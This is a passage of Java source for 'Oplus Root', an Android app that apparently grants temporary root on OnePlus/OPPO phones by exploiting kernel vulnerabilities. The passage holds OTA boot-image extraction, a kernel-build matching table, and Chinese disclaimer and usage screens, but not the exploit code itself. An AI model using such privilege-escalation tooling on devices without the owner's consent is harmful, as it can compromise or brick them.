                java.util.List<long[]> dst = new java.util.ArrayList<long[]>();
                for (PbField f : pbFields(opr, 0, opr.length)) {
                    if (f.num == 1 && f.wire == 0) type = (int) f.val;
                    else if (f.num == 2 && f.wire == 0) doff = f.val;
                    else if (f.num == 3 && f.wire == 0) dlen = f.val;
                    else if (f.num == 6 && f.wire == 2) {
                        long sb = 0, nb = 0;
                        for (PbField g : pbFields(f.bytes, 0, f.bytes.length)) {
                            if (g.num == 1 && g.wire == 0) sb = g.val;
                            if (g.num == 2 && g.wire == 0) nb = g.val;
                        }
                        dst.add(new long[]{sb, nb});
                    }
                }
                if (type == 6) continue;   /* ZERO */
                if (type != 0 && type != 1 && type != 8)
                    throw new Exception("boot 分区包含不支持的 op 类型 " + type);
                byte[] blob = otaRead(url, dataBase + doff, (int) dlen);
                byte[] raw;
                if (type == 0) {
                    raw = blob;
                } else if (type == 1) {
                    /* REPLACE_BZ：bzip2 */
                    org.apache.commons.compress.compressors.bzip2.BZip2CompressorInputStream bz =
                            new org.apache.commons.compress.compressors.bzip2.BZip2CompressorInputStream(
                                    new java.io.ByteArrayInputStream(blob));
                    java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
                    byte[] buf = new byte[1 << 16];
                    int n;
                    while ((n = bz.read(buf)) > 0) bo.write(buf, 0, n);
                    bz.close();
                    raw = bo.toByteArray();
                } else {
                    org.tukaani.xz.XZInputStream xz =
                            new org.tukaani.xz.XZInputStream(
                                    new java.io.ByteArrayInputStream(blob));
                    java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
                    byte[] buf = new byte[1 << 16];
                    int n;
                    while ((n = xz.read(buf)) > 0) bo.write(buf, 0, n);
                    xz.close();
                    raw = bo.toByteArray();
                }
                int pos = 0;
                for (long[] ex : dst) {
                    int off2 = (int) (ex[0] * blockSize);
                    int len2 = (int) (ex[1] * blockSize);
                    int cp = Math.min(len2, raw.length - pos);
                    if (cp > 0) System.arraycopy(raw, pos, img, off2, cp);
                    pos += len2;
                }
            }

            File out = new File(getCacheDir(), "ota_boot.img");
            FileOutputStream fo = new FileOutputStream(out);
            fo.write(img);
            fo.close();

            toastOnUi("OTA 推导：boot 已取出 " + img.length + " B，正在解析 profile…");
            String kv = runBootprofile(out);
            if (kv == null) throw new Exception("bootprofile 解析失败"
                    + (kpBpErr == null ? "" : "（" + kpBpErr + "）"));
            String rel = null;
            for (String line : kv.split("\n")) {
                if (line.startsWith("release=")) rel = line.substring(8).trim();
            }
            if (rel == null || rel.isEmpty()) throw new Exception("解析结果里没有 release");
            File dst = new File(kpStoreDir(), rel + ".timer.kv");
            FileOutputStream o = new FileOutputStream(dst);
            o.write(kv.getBytes("UTF-8"));
            o.close();
            try { out.delete(); } catch (Throwable ignored) {}
            writeImported99491(rel, kv);
            toastOnUi("OTA 推导成功：" + rel);
            runOnUiThread(new Runnable() {
                @Override public void run() { selectTab(1); }
            });
        } catch (Throwable t) {
            toastOnUi("OTA 推导失败: " + t.getMessage());
        }
    }

    private View buildDisclaimer() {
        ScrollView root = new ScrollView(this);
        root.setFillViewport(true);
        root.setOverScrollMode(View.OVER_SCROLL_NEVER);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{BG0, BG1, 0xFF081521}));

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setPadding(dp(18), dp(22) + systemBars()[0], dp(18), dp(104));
        root.addView(content, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        TextView back = label("\u2190", 21f, TEXT);
        back.setPadding(dp(2), dp(2), dp(10), dp(2));
        back.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { selectTab(2); }
        });
        head.addView(back);
        TextView dtitle = label("免责声明", 20f, TEXT);
        dtitle.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        head.addView(dtitle);
        content.addView(head);

        LinearLayout c1 = new LinearLayout(this);
        c1.setOrientation(LinearLayout.VERTICAL);
        c1.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        c1.setPadding(dp(16), dp(16), dp(16), dp(16));
        c1.setElevation(dp(1));
        LinearLayout.LayoutParams c1lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c1lp.topMargin = dp(16);
        content.addView(c1, c1lp);

        TextView p1 = label("仅限自有设备的安全研究，禁止用于他人设备或任何商业用途", 13f, TEXT);
        p1.setLineSpacing(dp(3), 1f);
        c1.addView(p1);
        TextView p2 = label("该流程直接读写内核内存，可能触发 kernel panic、丢失未保存数据、重启后无法开机。请先备份，并确认你能承担设备被重启或变砖的后果。因使用本工具造成的一切后果由使用者自行承担", 13f, TEXT);
        p2.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams p2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        p2lp.topMargin = dp(14);
        c1.addView(p2, p2lp);

        LinearLayout c2 = new LinearLayout(this);
        c2.setOrientation(LinearLayout.VERTICAL);
        c2.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        c2.setPadding(dp(16), dp(16), dp(16), dp(16));
        c2.setElevation(dp(1));
        LinearLayout.LayoutParams c2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c2lp.topMargin = dp(16);
        content.addView(c2, c2lp);

        TextView sh = label("软件声明", 15f, TEXT);
        sh.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        c2.addView(sh);
        TextView free = label("本软件完全免费", 13f, TEXT);
        free.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams frlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        frlp.topMargin = dp(12);
        c2.addView(free, frlp);
        TextView p3 = label("禁止用于任何违法违规用途 —— 包括但不限于：未经同意操作他人设备、绕过他人设备的访问控制、破解或篡改第三方服务、批量控制设备刷量、欺诈或其他不当获利。所操作的设备必须归你所有，或已得到所有者明确授权", 13f, TEXT);
        p3.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams p3lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        p3lp.topMargin = dp(12);
        c2.addView(p3, p3lp);

        return root;
    }

    private void openUsage() {
        if (pageHost == null) return;
        if (usagePage == null) usagePage = buildUsage();
        pageHost.removeAllViews();
        pageHost.addView(usagePage, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));
    }

    private View buildUsage() {
        ScrollView root = new ScrollView(this);
        root.setFillViewport(true);
        root.setOverScrollMode(View.OVER_SCROLL_NEVER);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{BG0, BG1, 0xFF081521}));

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setPadding(dp(18), dp(22) + systemBars()[0], dp(18), dp(104));
        root.addView(content, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        TextView back = label("\u2190", 21f, TEXT);
        back.setPadding(dp(2), dp(2), dp(10), dp(2));
        back.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { selectTab(2); }
        });
        head.addView(back);
        TextView utitle = label("使用方法", 20f, TEXT);
        utitle.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        head.addView(utitle);
        content.addView(head);

        /* 卡片 1：内置无线调试 */
        LinearLayout c1 = new LinearLayout(this);
        c1.setOrientation(LinearLayout.VERTICAL);
        c1.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        c1.setPadding(dp(16), dp(16), dp(16), dp(16));
        c1.setElevation(dp(1));
        LinearLayout.LayoutParams c1lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c1lp.topMargin = dp(16);
        content.addView(c1, c1lp);

        c1.addView(label("内置无线调试", 15f, TEXT));

        String[] steps = new String[]{
                "① 打开「无线调试」：点应用里的「无线调试」按钮（首次会申请通知 / 附近设备权限），随后自动跳到开发者选项，并在通知栏挂一条「等待配对码」的通知",
                "② 配对：在开发者选项里打开「无线调试」，点「使用配对码配对设备」；在下拉通知里直接回复弹窗显示的 6 位配对码（点通知上的「输入配对码」）。端口由应用通过 mDNS 自己找，不用手填",
                "③ 连接：通知变成「配对成功 / 正在连接」，状态芯片显示「无线 ADB 已连接」后，回主界面点「一键提权」",
                "不想用无线调试就用 Shizuku：点「请求授权」，状态显示「Shizuku 已授权」后同样点「一键提权」，两条通道二选一即可",
                "想手动填端口：长按「无线调试」按钮，弹出「无线调试（ADB）」对话框，填配对端口、配对码、连接端口后点「配对并连接」（只连已配对过的设备可以点「仅连接」）",
                "手机重启后无线调试开关会自己关掉，重新打开再连一次就行（多数情况不用重新配对）",
                "这个流程直接动内核内存。失败后建议先重启手机，也可以直接再次尝试；残留状态可能让连续重试更容易失败或触发内核异常"
        };
        for (int i = 0; i < steps.length; i++) {
            TextView t = label(steps[i], 13f, TEXT);
            t.setLineSpacing(dp(3), 1f);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            lp.topMargin = i == 0 ? dp(12) : dp(14);
            c1.addView(t, lp);
        }

        /* 卡片 2：其他说明 */
        LinearLayout c2 = new LinearLayout(this);
        c2.setOrientation(LinearLayout.VERTICAL);
        c2.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        c2.setPadding(dp(16), dp(16), dp(16), dp(16));
        c2.setElevation(dp(1));
        LinearLayout.LayoutParams c2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c2lp.topMargin = dp(16);
        content.addView(c2, c2lp);

        TextView ch = label("其他", 15f, TEXT);
        ch.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        c2.addView(ch);
        String[] extra = new String[]{
                "临时 root 不需要解锁 BL，重启后失效，需要重新执行。",
                "「运行状态」里能看到当前内核和自动匹配的引擎；「内核漏洞」列表可手动换一条，下方显示「当前选择：…」；「管理器」那一栏可选 KernelSU / APatch 等，默认自动识别。",
                "点「检查状态」刷新 Shizuku / 无线 ADB 与管理器状态；点「导出日志」保存完整日志；右上角「检查更新」检查新版本。",
                "「允许同一开机重复执行（高风险）」默认关闭，勾选后可在同一次开机内再次执行，不建议随意开启。"
        };
        for (int i = 0; i < extra.length; i++) {
            TextView t = label(extra[i], 13f, TEXT);
            t.setLineSpacing(dp(3), 1f);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            lp.topMargin = dp(12);
            c2.addView(t, lp);
        }

        return root;
    }

    private void openInBrowser(String url) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Throwable t) {
            toastOnUi("无法打开浏览器");
        }
    }

    private View buildAbout() {
        ScrollView root = new ScrollView(this);
        root.setFillViewport(true);
        root.setOverScrollMode(View.OVER_SCROLL_NEVER);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{BG0, BG1, 0xFF081521}));

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setGravity(Gravity.CENTER_HORIZONTAL);
        content.setPadding(dp(18), dp(36) + systemBars()[0], dp(18), dp(104));
        root.addView(content, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        BadgeView badge = new BadgeView(this);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(dp(96), dp(96));
        blp.topMargin = dp(30);
        content.addView(badge, blp);

        TextView name = label("Oplus Root", 25f, TEXT);
        name.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        nlp.topMargin = dp(16);
        content.addView(name, nlp);

        String ver = "v?";
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            ver = "v" + pi.versionName;
        } catch (Throwable ignored) {}
        TextView verView = label(ver, 12.5f, MUTED);
        LinearLayout.LayoutParams vlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        vlp.topMargin = dp(6);
        content.addView(verView, vlp);

        /* ---- 作者与致谢 ---- */
        TextView authorHead = label("作者与致谢", 11f, MUTED);
        authorHead.setLetterSpacing(0.12f);
        LinearLayout.LayoutParams ahlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        ahlp.topMargin = dp(26);
        content.addView(authorHead, ahlp);

        LinearLayout authorCard = new LinearLayout(this);
        authorCard.setOrientation(LinearLayout.HORIZONTAL);
        authorCard.setGravity(Gravity.CENTER_VERTICAL);
        authorCard.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        authorCard.setPadding(dp(14), dp(12), dp(14), dp(12));
        authorCard.setElevation(dp(1));
        LinearLayout.LayoutParams aclp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        aclp.topMargin = dp(10);
        content.addView(authorCard, aclp);

        android.graphics.Bitmap avatarBmp = loadAssetBitmap("author_avatar.jpg");
        if (avatarBmp != null) {
            authorCard.addView(new AvatarView(this, avatarBmp),
                    new LinearLayout.LayoutParams(dp(44), dp(44)));
        } else {
            TextView avatar = new TextView(this);
            avatar.setText("纸");
            avatar.setTextSize(15f);
            avatar.setTextColor(0xFFFFFFFF);
            avatar.setGravity(Gravity.CENTER);
            avatar.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
            avatar.setBackground(gradient(22, 0xFF0EA5E9, 0xFF14B8A6));
            authorCard.addView(avatar, new LinearLayout.LayoutParams(dp(44), dp(44)));
        }

        LinearLayout authorText = new LinearLayout(this);
        authorText.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams atlp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        atlp.leftMargin = dp(12);
        authorCard.addView(authorText, atlp);
        authorText.addView(label("纸伞舞枫叶", 15f, TEXT));
        TextView authorSub = label("开发维护与版本迭代", 11.5f, MUTED);
        LinearLayout.LayoutParams aslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        aslp.topMargin = dp(3);
        authorText.addView(authorSub, aslp);
        authorCard.addView(label("\u203A", 22f, MUTED), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        authorCard.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { openInBrowser(AUTHOR_URL); }
        });

        /* ---- 加入交流群（QQ 群） ---- */
        LinearLayout qqCard = new LinearLayout(this);
        qqCard.setOrientation(LinearLayout.HORIZONTAL);
        qqCard.setGravity(Gravity.CENTER_VERTICAL);
        qqCard.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        qqCard.setPadding(dp(16), dp(14), dp(14), dp(14));
        qqCard.setElevation(dp(1));
        LinearLayout.LayoutParams qlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        qlp.topMargin = dp(12);
        content.addView(qqCard, qlp);
        LinearLayout qqText = new LinearLayout(this);
        qqText.setOrientation(LinearLayout.VERTICAL);
        qqCard.addView(qqText, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        qqText.addView(label("加入交流群", 15f, TEXT));
        TextView qqSub = label("Oplus Root 交流群 · 点击加入 QQ 群聊", 11.5f, MUTED);
        LinearLayout.LayoutParams qslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        qslp.topMargin = dp(3);
        qqText.addView(qqSub, qslp);
        qqCard.addView(label("\u203A", 22f, MUTED), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        qqCard.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { openInBrowser(QQ_GROUP_URL); }
        });

        /* ---- 免责声明 ---- */
        LinearLayout dscCard = new LinearLayout(this);
        dscCard.setOrientation(LinearLayout.HORIZONTAL);
        dscCard.setGravity(Gravity.CENTER_VERTICAL);
        dscCard.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        dscCard.setPadding(dp(16), dp(14), dp(14), dp(14));
        dscCard.setElevation(dp(1));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        dlp.topMargin = dp(12);
        content.addView(dscCard, dlp);
        LinearLayout dscText = new LinearLayout(this);
        dscText.setOrientation(LinearLayout.VERTICAL);
        dscCard.addView(dscText, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        dscText.addView(label("免责声明", 15f, TEXT));
        TextView dscSub = label("使用前请阅读 · 仅限自有设备", 11.5f, MUTED);
        LinearLayout.LayoutParams dslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        dslp.topMargin = dp(3);
        dscText.addView(dscSub, dslp);
        dscCard.addView(label("\u203A", 22f, MUTED), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        dscCard.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { openDisclaimer(); }
        });

        /* ---- 使用方法 ---- */
        LinearLayout useCard = new LinearLayout(this);
        useCard.setOrientation(LinearLayout.HORIZONTAL);
        useCard.setGravity(Gravity.CENTER_VERTICAL);
        useCard.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        useCard.setPadding(dp(16), dp(14), dp(14), dp(14));
        useCard.setElevation(dp(1));
        LinearLayout.LayoutParams ulp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        ulp.topMargin = dp(12);
        content.addView(useCard, ulp);
        LinearLayout useText = new LinearLayout(this);
        useText.setOrientation(LinearLayout.VERTICAL);
        useCard.addView(useText, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        useText.addView(label("使用方法", 15f, TEXT));
        TextView useSub = label("怎么用 · 提权步骤与注意事项", 11.5f, MUTED);
        LinearLayout.LayoutParams uslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        uslp.topMargin = dp(3);
        useText.addView(useSub, uslp);
        useCard.addView(label("\u203A", 22f, MUTED), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        useCard.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { openUsage(); }
        });

        LinearLayout gh = new LinearLayout(this);
        gh.setOrientation(LinearLayout.HORIZONTAL);
        gh.setGravity(Gravity.CENTER_VERTICAL);
        gh.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        gh.setPadding(dp(16), dp(14), dp(14), dp(14));
        gh.setElevation(dp(1));
        LinearLayout.LayoutParams glp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        glp.topMargin = dp(14);
        content.addView(gh, glp);

        LinearLayout ghText = new LinearLayout(this);
        ghText.setOrientation(LinearLayout.VERTICAL);
        gh.addView(ghText, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        ghText.addView(label("在 GitHub 查看源码", 15f, TEXT));
        TextView ghRepo = label("touchscale/Oplus-Multi-Root", 11.5f, MUTED);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(3);
        ghText.addView(ghRepo, rlp);
        gh.addView(label("\u203A", 22f, MUTED), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        gh.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { openInBrowser(REPO_URL); }
        });

        TextView footer = label("仅用于自有设备 · 临时 root，重启后失效", 10f, 0xFF5F7C95);
        footer.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        flp.topMargin = dp(24);
        content.addView(footer, flp);

        return root;
    }

    private LinearLayout card() {
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        c.setPadding(dp(16), dp(16), dp(16), dp(16));
        c.setBackground(roundedStroke(CARD, 18, CARD_STROKE));
        c.setElevation(dp(1));
        return c;
    }

    private TextView chip() {
        TextView t = new TextView(this);
        t.setTextSize(10.5f);
        t.setIncludeFontPadding(false);
        t.setGravity(Gravity.CENTER);
        t.setPadding(dp(10), dp(5), dp(10), dp(5));
        t.setSingleLine(true);
        t.setEllipsize(android.text.TextUtils.TruncateAt.END);
        return t;
    }

    private Button pillButton(String text, boolean primary) {
        Button b = new Button(this);
        b.setText(text);
        b.setTextSize(13.5f);
        b.setAllCaps(false);
        b.setIncludeFontPadding(false);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setPadding(dp(14), 0, dp(14), 0);
        b.setGravity(Gravity.CENTER);
        b.setStateListAnimator(null);
        if (primary) {
            b.setTextColor(Color.WHITE);
            b.setBackground(ripple(gradient(15, 0xFF22D3EE, 0xFF3B82F6), 0x55FFFFFF));
        } else {
            b.setTextColor(0xFFCFE6F7);
            b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            b.setBackground(ripple(roundedStroke(0xFF15293B, 13, 0xFF27465E),
                    0x33FFFFFF));
        }
        return b;
    }

    private static final int CHIP_GRAY = 0;
    private static final int CHIP_GREEN = 1;
    private static final int CHIP_AMBER = 2;
    private static final int CHIP_RED = 3;
    private static final int CHIP_BLUE = 4;

    private void setChip(TextView v, String text, int style) {
        int fill, fg;
        switch (style) {
            case CHIP_GREEN: fill = 0xFF173B34; fg = 0xFF6EE7B7; break;
            case CHIP_AMBER: fill = 0xFF3B3120; fg = 0xFFFBBF24; break;
            case CHIP_RED:   fill = 0xFF3C2228; fg = 0xFFFCA5A5; break;
            case CHIP_BLUE:  fill = 0xFF1B3148; fg = 0xFF93C5FD; break;
            default:         fill = 0xFF172A3A; fg = 0xFF9FB6C9; break;
        }
        v.setText(text);
        v.setTextColor(fg);
        v.setBackground(rounded(fill, 100));
    }

    private void refreshEngineText() {
        if (match == null && !options.isEmpty()) {
            engineText.setText("匹配引擎  已导入 profile（" + options.size() + " 个选项）");
            engineText.setTextColor(0xFF7DD3FC);
            return;
        }
        if (match == null) {
            String id = (Build.MANUFACTURER + " " + Build.MODEL + " " + Build.DEVICE).toUpperCase();
            if (id.contains("PKX110") || id.contains("13T")) {
                engineText.setText("未匹配 · 一加13T / 一加 Ace6 / OPPO Reno14 Pro 17.0.1.200 已知构建为 6.6.118 g9bc / gb1422；当前内核请查看上方并导出日志");
            } else {
                engineText.setText("未匹配到受支持的内核 · 不会执行提权");
            }
            engineText.setTextColor(0xFFFCA5A5);
        } else {
            engineText.setText("匹配引擎  " + match[1] + "  ·  " + match[2]);
            engineText.setTextColor(0xFF7DD3FC);
        }
    }

    private String readRelease() {
        try {
            return android.system.Os.uname().release;
        } catch (Throwable t) {
            return System.getProperty("os.version", "?");
        }
    }

    private static String[] findRelease(String rel) {
        for (String[] row : MAP) {
            if (row[0].equals(rel)) return row;
        }
        // OTA builds occasionally add/remove a suffix while keeping the same
        // common-kernel hash.  Timer matches by hash substring, so keep those
        // OnePlus 13T / g242 revisions reachable (the Shark runner itself
        // still enforces its own exact release).
        if (rel.startsWith("6.6.118-android15-8-")) {
            if (rel.contains("g9bc34d5b0c79")) return rowFor("6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k");
            if (rel.contains("gb1422e39c313")) return rowFor("6.6.118-android15-8-gb1422e39c313-abogki552867473-4k");
        }
        if (rel.startsWith("6.12.69-android16-6-") && rel.contains("g242e1a07f878")) {
            return rowFor("6.12.69-android16-6-g242e1a07f878-ab15865446-4k");
        }
        if (rel.startsWith("6.6.118-android15-8-") && rel.contains("gcfe96e1b603c")) {
            return rowFor("6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k");
        }
        if (rel.startsWith("6.6.118-android15-8-") && rel.contains("ge10635625ae9")) {
            return rowFor("6.6.118-android15-8-ge10635625ae9-abogki577807702-4k");
        }
        if (rel.startsWith("6.6.118-android15-8-") && rel.contains("gec30016c2cfd")) {
            return rowFor("6.6.118-android15-8-gec30016c2cfd-abogki573470180-4k");
        }
        if (rel.startsWith("5.15.197-android13-8-") && rel.contains("g85a48af44353")) {
            return rowFor("5.15.197-android13-8-o-01328-g85a48af44353");
        }
        if (rel.startsWith("6.1.157-android14-11-") && rel.contains("g8d67660c4543")) {
            return rowFor("6.1.157-android14-11-o-g8d67660c4543");
        }
        return null;
    }

    private static String[] rowFor(String release) {
        for (String[] row : MAP) {
            if (row[0].equals(release)) return row;
        }
        return null;
    }

    /** Marketing name for this device, e.g. "一加 Ace 6". */
    private String deviceName() {
        String[] keys = {
                "ro.product.marketname", "ro.product.oplus.marketname",
                "ro.product.vendor.marketname", "ro.vendor.product.marketname",
                "ro.product.model.marketname", "ro.product.odm.marketname"
        };
        for (String k : keys) {
            String v = sysProp(k, "");
            if (!v.isEmpty() && !v.equalsIgnoreCase(Build.MODEL)) return v;
        }
        String m = Build.MODEL;
        if (m.contains("PLQ110")) return "一加 Ace 6";
        if (m.contains("PJX110")) return "一加 Ace 3 Pro";
        if (m.contains("PLK110")) return "一加 15";
        if (m.contains("PKX110")) return "一加 13T";
        if (m.contains("PKJ110")) return "OPPO Find X8 Ultra";
        if (m.contains("CPH2649") || m.contains("CPH2653")) return "一加 13";
        return m;
    }

    /** Read a system property through getprop; empty when the ROM lacks it. */
    private String sysProp(String key, String fallback) {
        try {
            Process p = new ProcessBuilder("/system/bin/getprop", key)
                    .redirectErrorStream(true).start();
            java.io.BufferedReader br = new java.io.BufferedReader(
                    new java.io.InputStreamReader(p.getInputStream(), "UTF-8"));
            String line = br.readLine();
            br.close();
            p.waitFor();
            if (line != null) {
                line = line.trim();
                if (!line.isEmpty()) return line;
            }
        } catch (Throwable ignored) {}
        return fallback;
    }

    private void persistLog(String line) {
        try {
            File f = new File(getFilesDir(), "last-run.log");
            FileOutputStream fos = new FileOutputStream(f, true);
            fos.write((line + "\n").getBytes("UTF-8"));
            fos.close();
            if (f.length() > 512 * 1024) {
                /* keep the tail only */
                FileInputStream fis = new FileInputStream(f);
                byte[] all = new byte[(int) f.length()];
                int n = fis.read(all);
                fis.close();
                int start = Math.max(0, n - 256 * 1024);
                FileOutputStream cut = new FileOutputStream(f);
                cut.write(all, start, n - start);
                cut.close();
            }
        } catch (Throwable ignored) {}
    }

    private void restoreLog() {
        try {
            File f = new File(getFilesDir(), "last-run.log");
            if (!f.exists() || f.length() == 0) return;
            FileInputStream fis = new FileInputStream(f);
            byte[] all = new byte[(int) f.length()];
            int n = fis.read(all);
            fis.close();
            if (n <= 0) return;
            String prev = new String(all, 0, n, "UTF-8");
            log.append("===== 上次运行日志 =====\n").append(prev)
                    .append("===== 本次运行 =====\n");
            logView.setText(log.toString());
        } catch (Throwable ignored) {}
    }

    private void append(final String s) {
        ui.post(new Runnable() {
            @Override public void run() {
                if (log.length() > 160000) {
                    log.delete(0, log.length() - 120000);
                }
                log.append(s).append('\n');
                logView.setText(log.toString());
                persistLog(s);
                if (logAutoScroll) {
                    logScroll.post(new Runnable() {
                        @Override public void run() {
                            logScroll.fullScroll(View.FOCUS_DOWN);
                        }
                    });
                }
            }
        });
    }

    private void setStatus(final int style, final String text) {
        ui.post(new Runnable() {
